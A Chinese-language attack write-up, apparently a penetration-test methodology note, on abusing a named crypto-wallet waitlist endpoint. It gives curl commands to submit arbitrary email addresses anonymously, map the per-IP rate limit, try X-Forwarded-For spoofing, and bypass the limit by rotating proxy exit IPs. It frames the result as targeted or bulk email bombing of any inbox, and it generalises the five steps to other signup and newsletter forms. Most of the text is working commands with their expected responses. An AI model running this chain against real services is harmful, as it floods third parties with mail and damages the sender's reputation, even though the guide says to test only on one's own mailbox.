# 匿名邮箱触发型接口：限速按源 IP 的绕过与邮件轰炸面

## 前置条件
- 目标存在匿名可写的邮箱登记/发信接口（本例 `POST https://waitlist.ex5wallet.com/v1/waitlist`）
- 无需账号、Cookie、令牌；`Origin` 需为目标前端域（本例 `https://ex5wallet.com`）
- 一个**可控收件邮箱**用于确认投递（临时邮箱即可，本例用 mail.tm 类服务）
- 至少两个出口 IP：本机直连 + 代理池节点（只要能换 IP 即可）
- 了解：这条链会真实向指定地址发信，验证时只打自己的邮箱，控制样本量

## 1) 匿名提交，确认接口收单
```bash
curl -sS -i --noproxy '*' -X POST 'https://waitlist.ex5wallet.com/v1/waitlist' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://ex5wallet.com' \
  --data '{"email":"<你自己的可控邮箱>","locale":"en","website":""}'
```
判据：`HTTP/2 202` + `access-control-allow-origin: https://ex5wallet.com` + body `{"ok": true}`

> `website` 是蜜罐/反机器人字段，保持空字符串；`locale` 取页面支持的枚举值。

## 2) 确认信确实投递（关键一步，不回显就不成立）
在收件箱读取官方发件域来信，本例：
```
From: noreply@ex5wallet.com
Subject: Confirm your email for the EX5 Card waitlist
```
正文含两个链接：
```
https://waitlist.ex5wallet.com/v1/confirm?t=<一次性 token，约 43 字符>
https://waitlist.ex5wallet.com/v1/unsubscribe?i=<数字>&s=<32 位 hex 签名>
```
判据：**收到信**才算「可对任意地址触发邮件」成立；接口只回 202 不足以证明。

## 3) 摸出限速阈值（同一出口不换 IP）
```bash
for i in $(seq 1 10); do
  curl -sS -o /dev/null -w "%{http_code}\n" --noproxy '*' \
    -X POST 'https://waitlist.ex5wallet.com/v1/waitlist' \
    -H 'Content-Type: application/json' -H 'Origin: https://ex5wallet.com' \
    --data '{"email":"<你的可控邮箱>","locale":"en","website":""}'
  sleep 1
done
```
判据：前若干发 202，约第 6 发起固定为
```
HTTP/2 429
{"ok": false, "error": "rate_limited"}
```
（响应体很短，约 38 字节）

## 4) 证明限速 key 不是可伪造的请求头
同一出口、同一时刻，给请求加上自报头再打：
```bash
curl -sS -i --noproxy '*' -X POST 'https://waitlist.ex5wallet.com/v1/waitlist' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://ex5wallet.com' \
  -H 'X-Forwarded-For: 203.0.113.77' \
  -H 'X-Real-IP: 203.0.113.77' \
  --data '{"email":"<你的可控邮箱>","locale":"en","website":""}'
```
判据：仍为 `429 rate_limited` → 服务端处于 Cloudflare 之后、不采信客户端自报 IP，**头伪造这条路不通**。

## 5) 换出口即绕过
换一个出口 IP（代理池节点）重放第 1 步的原始请求：
```bash
curl -sS -i -x 'http://<user>:<pass>@<proxy-host>:<port>' -X POST \
  'https://waitlist.ex5wallet.com/v1/waitlist' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://ex5wallet.com' \
  --data '{"email":"<你的可控邮箱>","locale":"en","website":""}'
```
判据：立刻回到 `HTTP/2 202 {"ok": true}`。
可用 `cf-ray` 尾部的机场码确认出口真的换了（本例由 `HKG` 变为 `DUS`），避免「以为换了其实还是同一出口」的假结论。

## 结论与影响
- 限速计数键 = 真实源 IP → 一个出口约 6 发额度，出口池 N 个即 N×6 发/轮，可无限续；
- 收单方是官方发件域，收件人看到的是可信品牌的确认信 → 可对任意邮箱做定向/批量轰炸，并消耗发件域信誉（易被收件方打成垃圾来源）；
- 同一邮箱重复提交仍返回 202（不去重），放大噪声；
- 未加密确认 token / 退订签名（`t=`、`s=`）由服务端签发，本漏洞不涉及token 可预测性。

## 失败时的常见原因
- **只看到 202 就下结论**：必须拿到真实来信，否则可能只是入队丢弃（假肯定）。
- **用已放弃/无 MX 的域名做收件人**：服务端仍回 202，但信被退，看起来像「不发信」。
- **只用一个出口硬打**：永远停在 429，会误判「接口有限速、不可用」。
- **以为换 XFF 就能绕过**：本类站点前置 CDN，XFF/X-Real-IP 无效，必须换**真实出口**。
- **`website` 蜜罐字段填了值**：最常见的人为失误。
- **Origin 缺失或不匹配**：被 CORS/来源校验挡掉，表现为 4xx 而非 202。
- **代理节点被目标封或返回自己 CDN 的拦截页**：先用 `cf-ray`/响应头确认是源站回包再判定。

## 复用提示
同类接口（waitlist / newsletter / 邀请预约 / 注册预登记）都按这五步走：匿名收单 → 真收信 → 摸阈值 → 验头是否可伪造 → 换出口复位。若第 4 步换伪造头就复位了，那属于「限速 key 可伪造」另一类（更严重），此时不必换出口。
